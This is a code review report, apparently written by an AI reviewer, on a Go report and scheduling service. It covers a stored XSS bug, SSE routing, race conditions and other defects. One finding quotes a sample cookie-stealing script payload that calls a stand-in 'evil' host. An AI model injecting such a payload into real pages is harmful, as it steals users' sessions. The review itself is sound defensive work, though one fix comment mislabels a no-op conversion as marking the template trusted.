---
phase: 06-report-sched
reviewed: 2026-08-09T14:30:00Z
depth: standard
files_reviewed: 36
files_reviewed_list:
  - cmd/server/main.go
  - internal/assets/embed.go
  - internal/db/seed.go
  - internal/handler/api.go
  - internal/handler/import.go
  - internal/handler/report.go
  - internal/handler/router.go
  - internal/handler/schedule.go
  - internal/handler/sync.go
  - internal/middleware/jwt.go
  - internal/model/rbac.go
  - internal/service/errors.go
  - internal/service/import/errors.go
  - internal/service/import/failure_report.go
  - internal/service/import/hub.go
  - internal/service/import/material.go
  - internal/service/report/autoreport.go
  - internal/service/report/errors.go
  - internal/service/report/excel.go
  - internal/service/report/instance.go
  - internal/service/report/pdf.go
  - internal/service/report/render.go
  - internal/service/report/template.go
  - internal/service/schedule/dispatcher.go
  - internal/service/schedule/errors.go
  - internal/service/schedule/instance.go
  - internal/service/schedule/jobs.go
  - internal/service/schedule/jobs/attachment_gc.go
  - internal/service/schedule/jobs/auto_report.go
  - internal/service/schedule/jobs/overdue_task_reminder.go
  - internal/service/schedule/jobs/result.go
  - internal/service/sync/config.go
  - internal/service/sync/errors.go
  - internal/service/sync/mock.go
  - internal/service/sync/retry.go
findings:
  critical: 2
  warning: 9
  info: 6
  total: 17
status: issues_found
---

# Phase 6: Code Review Report

**Reviewed:** 2026-08-09T14:30:00Z
**Depth:** standard
**Files Reviewed:** 36
**Status:** issues_found

## Summary

Phase 6 (report-sched) delivers substantial functionality: cron-driven scheduler with atomic claim + worker pool + panic recovery, report rendering (HTML/PDF/Excel), Excel streaming import with SSE progress hub, and Mock ERP/MES sync. The scheduler dispatch path is well-designed — `RowsAffected==0` claim check, `safeInvoke` panic isolation, bounded semaphore, and `wg.Wait` shutdown are all sound. Sentinel error codes (10021-10029 / 10070-10074 / 10080-10083 / 10086-10088) are collision-free.

However, two BLOCKER issues must be fixed before ship:

1. **Stored XSS in report HTML preview** — `internal/service/report/render.go` uses `text/template` under the explicit (and factually wrong) belief that it auto-escapes bound data. It does not. Tester-controlled `test_record_item.value_text` flows unescaped into the admin-viewed HTML preview.

2. **SSE stream route is unusable as designed** — `internal/handler/router.go` registers `/import/materials/:job_id/stream` inside a route group that applies `middleware.JWT`, which aborts EventSource requests (no `Authorization` header) before the handler's `authFromQueryOrHeader` can run.

Several additional concurrency/correctness issues (lost-update races in `Save`-based updates, non-atomic version chain, daily duplicate report generation) should also be addressed.

## Critical Issues

### CR-01: Stored XSS — `text/template` does NOT auto-escape HTML

**File:** `internal/service/report/render.go:81-115` (also affects `validateTemplateSyntax:122-129`)
**Issue:**

`RenderHTML` uses `text/template` while its comments repeatedly assert that `text/template` auto-escapes bound data:

> `// text/template 默认 auto-escape bound data 中的 < > & ' " → entity` (line 82)
> `// text/template 默认 auto-escape（在 execute 阶段）` (line 123)

This is factually wrong. Only `html/template` auto-escapes HTML; `text/template` performs **no** escaping of any kind. As a result, every field of `ReportData` is interpolated raw into the HTML response served by `GET /api/v1/reports/:id/preview` (which the comment in `handler/report.go:304` confirms is consumed via iframe `srcdoc`, executing any embedded scripts).

The data path is reachable with attacker-controlled content. `buildReportData` in `instance.go:282-299` projects `test_record_item` rows into `ItemRow`, including:

```go
if it.ValueText != "" {
    row.MeasuredText = it.ValueText   // tester-controlled
}
```

`test_record_item.value_text` is the storage field for text/enum-type inspection parameters, populated when testers submit records (the `testrecord` service accepts client input). A tester who submits `<script>fetch('//evil/'+document.cookie)</script>` as a value stores it durably; when an admin later generates and previews a report for that batch, the script executes in the admin's session. This is a privilege-escalation vector from `tester` → `admin`.

Other reachable attacker-controllable fields include batch codes, product names, defect codes/notes, and tester usernames (whichever the role can mutate).

The claimed threat-model mitigation T-06-02-1 is therefore not actually in effect.

**Fix:**

Switch to `html/template`, marking the admin-authored template scaffolding as trusted via `template.HTML`:

```go
import "html/template"

func RenderHTML(content string, data ReportData) (string, error) {
    if len(data.InspectionItems) > MaxInspectionItems {
        return "", fmt.Errorf("...: %w", ErrRenderFailed)
    }
    // html.template escapes ALL bound data contextually.
    // Admin-authored HTML scaffolding is marked trusted via template.HTML,
    // so <h1>...</h1> in the template passes through but {{.MeasuredText}}
    // is escaped per HTML-data context.
    tmpl, err := template.New("report").Parse(string(template.HTML(content))) // parse as trusted
    if err != nil { return "", ... }
    var buf bytes.Buffer
    if err := tmpl.Execute(&buf, data); err != nil { return "", ... }
    return buf.String(), nil
}
```

Alternatively, keep `text/template` but pre-escape every string field of `ReportData` (and `ItemRow`, `SignatureRow`) via `template.HTMLEscapeString` before binding — more invasive and easier to forget on future fields, so `html/template` is preferred. Either way, `validateTemplateSyntax` should also switch to `html/template` so parse-time error semantics match.

### CR-02: SSE stream route is wrapped in `middleware.JWT` — endpoint returns 401 to every EventSource client

**File:** `internal/handler/router.go:401-414`
**Issue:**

The stream route is registered inside a group that applies JWT at the group level:

```go
imports := v1.Group("/import/materials", middleware.JWT(authSvc))   // line 401
{
    imports.POST("", middleware.RequirePerm(model.PermImportMaterial), api.HandleImportMaterials)
    imports.GET("/:job_id",  middleware.RequirePerm(model.PermImportMaterial), api.HandleGetImportJob)
    imports.GET("/:job_id/stream", api.HandleImportStream)            // line 409-410
    imports.GET("/:job_id/failures", ...)
}
```

Gin applies group-level middleware to every route in the group, including `/:job_id/stream`. The handler's own docstring explicitly states the design intent (file `internal/handler/import.go:147-158`):

> "路由层把 SSE 改成「不挂 JWT 中间件」（让本 handler 自己解析 token）；router.go 已按此设计"

This is contradicted by the actual router. The `middleware.JWT` function (`internal/middleware/jwt.go:86-117`) reads only `c.GetHeader("Authorization")` and aborts with 401 if it is missing or not `Bearer`-prefixed:

```go
raw := c.GetHeader("Authorization")
if raw == "" || !strings.HasPrefix(raw, "Bearer ") {
    writeUnauthorized(c, "缺少 Bearer token")
    c.Abort()
    return
}
```

EventSource API cannot send custom headers, so a compliant browser EventSource request carries no `Authorization`. The result: every SSE request is rejected with `401 {code:10001,...}` before `HandleImportStream` (and its `authFromQueryOrHeader` token-from-query fallback) ever runs. The entire SSE progress feature is dead in any browser EventSource client.

**Fix:**

Move the stream route outside the JWT-wrapped group and let `HandleImportStream`'s `authFromQueryOrHeader` be the sole auth path for SSE:

```go
// Imports without JWT group middleware — each route declares its own.
v1.POST("/import/materials",
    middleware.JWT(authSvc), middleware.RequirePerm(model.PermImportMaterial),
    api.HandleImportMaterials)
v1.GET("/import/materials/:job_id",
    middleware.JWT(authSvc), middleware.RequirePerm(model.PermImportMaterial),
    api.HandleGetImportJob)
// SSE: handler does its own ?token= auth (EventSource cannot send Authorization).
v1.GET("/import/materials/:job_id/stream", api.HandleImportStream)
v1.GET("/import/materials/:job_id/failures",
    middleware.JWT(authSvc), middleware.RequirePerm(model.PermImportMaterial),
    api.HandleDownloadImportFailures)
```

(See also WR-06 — once CR-02 is fixed, the handler must add its own `PermImportMaterial` check inside `authFromQueryOrHeader` to avoid an authorization gap.)

## Warnings

### WR-01: Lost-update race in `Service.UpdateJob` (`Save` overwrites dispatcher's atomic claim)

**File:** `internal/service/schedule/instance.go:136-179`
**Issue:**

`UpdateJob` does a full-row `s.DB.Save(&job)` after mutating in-memory fields. `Save` writes every column, including `next_run_at`, `last_run_at`, and `fail_count`, which are concurrently mutated by `Dispatcher.dispatch` (atomic claim `Updates` at `dispatcher.go:200-206`) and `bumpFailCount` (`dispatcher.go:280-287`).

Sequence that loses data:
1. `UpdateJob`: `First(&job)` at line 141 — reads `next_run_at = T0` (in the past).
2. Concurrent `dispatch`: atomic UPDATE advances `next_run_at` to T1 (future) and `last_run_at` to now.
3. `UpdateJob`: `Save(&job)` writes back the in-memory row including the stale `next_run_at = T0` (when `in.CronSpec == nil`) and stale `last_run_at`.

After step 3, `next_run_at` is back in the past, so the next tick re-dispatches the same job — duplicate execution. The same pattern reverts `fail_count` increments. SQLite WAL's single-writer doesn't prevent this because the read at step 1 and write at step 3 are separate statements with no transaction/row lock.

The same `Save`-based lost-update pattern exists in `internal/service/sync/config.go:154` (`UpdateConfig` vs `RunConfig`'s `last_sync_at` write) and `internal/service/report/template.go:250` (`UpdateTemplate` content-unchanged branch).

**Fix:**

Use targeted column updates instead of full-row `Save`:

```go
updates := map[string]any{}
if in.Name != nil { updates["name"] = strings.TrimSpace(*in.Name) }
if in.CronSpec != nil { updates["cron_spec"] = spec; updates["next_run_at"] = next }
if in.Payload != nil { updates["payload"] = *in.Payload }
if in.Status != nil { updates["status"] = *in.Status }
if in.Remark != nil { updates["remark"] = *in.Remark }
if err := s.DB.WithContext(ctx).Model(&model.ScheduleJob{}).
    Where("id = ?", jobID).Updates(updates).Error; err != nil { ... }
```

This leaves `next_run_at`/`last_run_at`/`fail_count` untouched on the (common) cron-spec-unchanged path.

### WR-02: `UpdateTemplate` version chain is not transactional

**File:** `internal/service/report/template.go:217-239`
**Issue:**

When content changes, the function does two writes:
1. `s.DB.Model(&old).Update("enabled", false)` — soft-disable old version.
2. `s.DB.Create(&newTpl)` — insert new version.

These are not wrapped in `s.DB.Transaction(...)`. If step 2 fails (DB error, unique-index conflict on `code` if a parallel request raced, etc.), step 1 has already committed. Result: the template's `code` has zero enabled rows — `resolveTemplate` (`instance.go:367-378`) returns `ErrTemplateNotFound` for every subsequent report generation against that code. The version chain is silently orphaned with no recovery path short of an admin manually re-enabling a row.

**Fix:**

```go
err := s.DB.WithContext(ctx).Transaction(func(tx *gorm.DB) error {
    if err := tx.Model(&old).Update("enabled", false).Error; err != nil {
        return err
    }
    return tx.Create(&newTpl).Error
})
```

### WR-03: SSE stream is structurally incapable of delivering real-time progress (synchronous POST)

**File:** `internal/handler/import.go:86-119`
**Issue:**

`HandleImportMaterials` is synchronous:

```go
jobID, err := h.ImportJob.StreamMaterials(c.Request.Context(), a, file, "Sheet1")  // blocks until done
...
c.JSON(... Data: toImportJobDTO(job))   // returns jobID only after completion
```

`StreamMaterials` (`material.go:164-298`) blocks until the entire import finishes; the response with `jobID` is only sent afterward. The frontend can only open the SSE stream (`/import/materials/:job_id/stream`) once it knows the `jobID` — i.e. after the import has already completed.

By that time, every `publishProgress` event has been emitted into the Hub with zero subscribers (Hub.Publish with drop-on-slow against an empty subscriber set is a no-op). The just-subscribed SSE channel will receive only the initial `"subscribed"` event and 15-second heartbeats — never any progress events, never even the terminal `completed`/`failed` event (those were published before subscription).

The entire SSE infrastructure (hub, subscriber cap, heartbeat loop, ?token= auth, see also CR-02) is therefore non-functional for the stated purpose. The docstring at `import.go:103-104` ("前端 POST 后立即 GET ... 订阅（即便 POST 已结束，Hub 仍持有最近的订阅者）") is incorrect — the Hub does not retain or replay past events.

**Fix:**

Either (a) dispatch `StreamMaterials` to a goroutine and return `jobID` immediately so the frontend can subscribe while import runs (requires careful context/timeout management), or (b) drop the SSE infrastructure and have the frontend poll `GET /import/materials/:job_id` until status is terminal. Option (a) is the only one that delivers on the SSE UX promise.

### WR-04: `auto_report_completed_batch` regenerates duplicate reports on every daily tick

**File:** `internal/service/schedule/jobs/auto_report.go:87-116`
**Issue:**

Each daily tick (cron `0 9 * * *`) finds **all** batches with `status = completed` and calls `GenerateForBatch` for each. There is no idempotency check — no "has this batch already had a report generated?" guard. A batch that completes on day 1 will get a fresh `ReportInstance` row generated on day 1, day 2, day 3, … ad infinitum.

After 30 days, a single completed batch has 30 duplicate report instances; with N completed batches the table grows by N rows per day with no ceiling. The seed remark ("给完工批次自动生成测试报告") implies a one-shot generation per batch, not daily regeneration.

**Fix:**

Add an existence check before generating:

```go
for i := range batches {
    var existing int64
    if err := h.db.WithContext(ctx).Model(&model.ReportInstance{}).
        Where("batch_id = ?", batches[i].ID).Count(&existing).Error; err != nil {
        lastErr = err; continue
    }
    if existing > 0 { succeeded++; continue }   // already reported
    _, err := gen.GenerateForBatch(ctx, a, batches[i].ID, defaultTemplateID)
    ...
}
```

### WR-05: `authFromQueryOrHeader` authenticates but does not enforce `PermImportMaterial`

**File:** `internal/handler/import.go:330-366`
**Issue:**

The handler parses the JWT, looks up the actor, and injects it via `middleware.PutGin(c, actorVal)`. It never calls `a.HasPerm(model.PermImportMaterial)`. The route is intentionally registered without `RequirePerm` (comment at `router.go:398-410` cites "buffering middleware" avoidance).

Once CR-02 is fixed and `authFromQueryOrHeader` actually runs, any authenticated user — including the read-only `viewer` role — can subscribe to the SSE stream of any job. Combined with `allocJobID` (`material.go:427-432`) producing sequential IDs from 1, a viewer can enumerate `GET /import/materials/:job_id/stream` for every job and observe other users' import progress (row counts, failure counts) — an authorization gap plus minor information disclosure. The `role:viewer` matrix in `model/rbac.go:204-230` does not grant `PermImportMaterial`, so the design intent is clearly to deny viewers.

**Fix:**

After `middleware.PutGin(c, actorVal)`, add:

```go
if !actorVal.HasPerm(model.PermImportMaterial) {
    c.AbortWithStatusJSON(http.StatusForbidden, Envelope{
        Code: service.CodeForbidden, Message: "无权限",
    })
    return false
}
```

### WR-06: `RenderHTML` panic recovery silently returns `("", nil)`

**File:** `internal/service/report/render.go:104-115`
**Issue:**

```go
defer func() {
    _ = recover()
}()

var buf bytes.Buffer
if err := tmpl.Execute(&buf, data); err != nil {
    return "", fmt.Errorf("render html: execute: %w: %v", ErrRenderFailed, err)
}
return buf.String(), nil
```

The function uses non-named returns, so the deferred `recover()` cannot set return values. If `tmpl.Execute` panics (the comment hand-waves "实践中触发不到" but template execution on malformed bound data — e.g., a `text/template` call on a `nil` map field under `range` — can panic), control transfers to the deferred recover with the function's return values set to their zero values: `("", nil)`. The handler then serves an empty HTML document with `code: 0, message: "ok"` — the user sees a blank report with no error surfaced.

**Fix:**

Use named returns and propagate the panic as an error:

```go
func RenderHTML(content string, data ReportData) (html string, err error) {
    defer func() {
        if r := recover(); r != nil {
            err = fmt.Errorf("render html: panic: %v: %w", r, ErrRenderFailed)
            html = ""
        }
    }()
    ...
}
```

### WR-07: `HandleImportStream` writes SSE headers before checking subscriber cap

**File:** `internal/handler/import.go:186-200`
**Issue:**

```go
c.Header("Content-Type", "text/event-stream")
c.Header("Cache-Control", "no-cache")
c.Header("Connection", "keep-alive")
c.Header("X-Accel-Buffering", "no")
c.Status(http.StatusOK)

ch := h.ImportHub.Subscribe(jobID)
if ch == nil {
    c.JSON(http.StatusServiceUnavailable, Envelope{...})
    return
}
```

The SSE headers and `Status(200)` are committed before `Subscribe` can fail with nil. In current gin this happens to work — `c.Status` stores the code in the `responseWriter` without flushing, and `c.JSON(503, ...)` later overwrites both code and `Content-Type`. But this ordering is fragile: it relies on gin's deferred-write semantics, and any future middleware that calls `c.Writer.Flush()` between these two points would commit a 200 / `text/event-stream` response followed by JSON bytes — an irrecoverably malformed response. Defensive ordering is cheap.

**Fix:**

Subscribe first; only set SSE headers once subscription succeeds:

```go
ch := h.ImportHub.Subscribe(jobID)
if ch == nil {
    c.JSON(http.StatusServiceUnavailable, Envelope{...})
    return
}
defer h.ImportHub.Unsubscribe(jobID, ch)

c.Header("Content-Type", "text/event-stream")
c.Header("Cache-Control", "no-cache")
c.Header("Connection", "keep-alive")
c.Header("X-Accel-Buffering", "no")
c.Status(http.StatusOK)
```

### WR-08: `Service.CreateConfig` does not validate `Direction` / `System` enum values

**File:** `internal/service/sync/config.go:57-98`
**Issue:**

`CreateConfig` only validates that `Code`/`Name`/`System` are non-empty and (for Direction) defaults empty to `inbound`. It does not validate that non-empty `Direction` values are within `model.SyncDirection`'s allowed set, nor that `System` is one of the expected values (`erp` / `mes`). An admin can store `Direction="sideways"`, `System="fake-system"`, or arbitrary strings, which are then persisted and surfaced to the frontend. Mock behavior itself doesn't care (it only seeds off `cfg.ID`), but list views, filtering, and future real integrations will see garbage values.

**Fix:**

```go
switch in.Direction {
case "", model.SyncDirectionInbound, model.SyncDirectionOutbound:
    // ok (empty defaulted below)
default:
    return nil, service.Validation(map[string]string{"direction": "must be inbound or outbound"})
}
// likewise for System against {"erp", "mes"}
```

### WR-09: `RetryLog` does not honor `cfg.Enabled` (inconsistent with `RunConfig`)

**File:** `internal/service/sync/retry.go:44-88`
**Issue:**

`RunConfig` (`retry.go:159-175`) refuses to execute a disabled config with `service.ErrSyncConfigDisabled`. `RetryLog` loads the original log's config and unconditionally re-executes via `MockRun` regardless of the config's current `Enabled` state. The plan comment ("unbounded manual retry allowed; admin gated") justifies unbounded *count*, but says nothing about disabling the escape hatch. An admin who disables a config expecting "no more runs" can still trigger fresh runs via retry. Either the inconsistency is unintended, or `RetryLog` should explicitly document "intentionally bypasses disabled check (admin override)".

**Fix:**

Either apply the same `if !cfg.Enabled { return ErrSyncConfigDisabled }` check, or add an explicit comment + accept the inconsistency as designed.

## Info

### IN-01: Dead package-level var `tokenTTLDuration` misleads readers about JWT lifetime

**File:** `internal/middleware/jwt.go:135`
**Issue:**

```go
var tokenTTLDuration = 24 * time.Hour
```

This var is never referenced in `jwt.go` or any other production file (comment says "仅用于测试"). Its presence implies the JWT TTL is 24h. The actual TTL lives inside `auth.Service.ParseToken` / token construction (out of scope). Readers will reach wrong conclusions about token lifetime.

**Fix:** Move the var into the `_test.go` file that uses it, or delete it.

### IN-02: `SyncLog.Message` column is overloaded as polymorphic JSON-or-prefixed-JSON

**File:** `internal/service/sync/retry.go:80` and `mock.go:180`
**Issue:**

`RunConfig` writes `Message = result.PayloadJSON` (raw JSON). `RetryLog` writes `Message = "[retry of #X] " + result.PayloadJSON`. The column carries two shapes with no type discriminator. Any future code that does `json.Unmarshal(log.Message, ...)` will break on retry-log rows. The plan ack'd "no new column" as an invariant, so the overload is intentional, but it stores structured data in a free-text field.

**Fix:** Document the two shapes prominently in the model and provide a parser helper (`ParseLogMessage(msg) (kind, originalLogID, payload)`).

### IN-03: `MockRun` hardcodes a stale timestamp `"2026-08-09T00:00:00Z"`

**File:** `internal/service/sync/mock.go:169`
**Issue:**

The hardcoded timestamp was chosen for test determinism but is frozen to "today" at write time. After August 2026, mock payloads surfaced in the sync logs UI will show an obviously stale timestamp. Comment explains the rationale but doesn't address the long-term UX oddity.

**Fix:** Drop the timestamp from the persisted payload (it duplicates `SyncLog.StartedAt`), or pin to an obviously-synthetic value like `"1970-01-01T00:00:00Z"`.

### IN-04: `overdue_task_reminder` raw JOIN hardcodes table names

**File:** `internal/service/schedule/jobs/overdue_task_reminder.go:42-43`
**Issue:**

```go
Joins("JOIN board_columns ON board_columns.id = test_tasks.column_id")
```

Hardcodes the GORM-derived table names `board_columns` and `test_tasks`. If either model's `TableName()` is overridden or naming strategy changes, the JOIN silently references a non-existent table and the scan fails at runtime. The error path is correct (returns `Failed`), so this is robustness, not correctness.

**Fix:** Use `Joins("JOIN " + model.BoardColumn{}.TableName() + " ON ...")` to keep it in sync with model changes.

### IN-05: `Hub.publishLocked` send loop relies on an undocumented "never-close" invariant

**File:** `internal/service/import/hub.go:92-135`
**Issue:**

`Unsubscribe` deliberately does not close the channel (correctly noted in the comment as preventing send-on-closed panic). The `publishLocked` send loop runs without holding any lock, relying entirely on this invariant for safety. The design is sound for the current code, but the invariant is enforced only by comments — any future contributor who adds channel closing (a common Go idiom for "subscriber done") introduces a race that no test will catch until production traffic hits it.

**Fix:** Add a code-level assertion or refactor to send via a helper that double-checks the channel is still in the map under lock. At minimum, add a unit test that exercises concurrent Publish + Unsubscribe at high frequency.

### IN-06: `AutoReportHandler` uses a buffered channel as a mutex instead of `sync.Mutex`

**File:** `internal/service/schedule/jobs/auto_report.go:47-73`
**Issue:**

```go
mu  chan struct{} // buf=1 mutex，避免额外 import sync
```

The `mu chan struct{}` with buf=1 plus `mu <- struct{}{}` / `<-mu` is a hand-rolled mutex. The comment cites "avoid importing sync" as motivation, but `sync` is already transitively available and is the standard idiom — Go reviewers will flag this as needlessly clever. Functionally correct, but a style smell that hurts maintainability.

**Fix:** Replace with `sync.RWMutex` (or `sync.atomic.Pointer[ReportGenerator]` per the comment's own suggestion) for the late-binding field.

---

_Reviewed: 2026-08-09T14:30:00Z_
_Reviewer: Claude (gsd-code-reviewer)_
_Depth: standard_
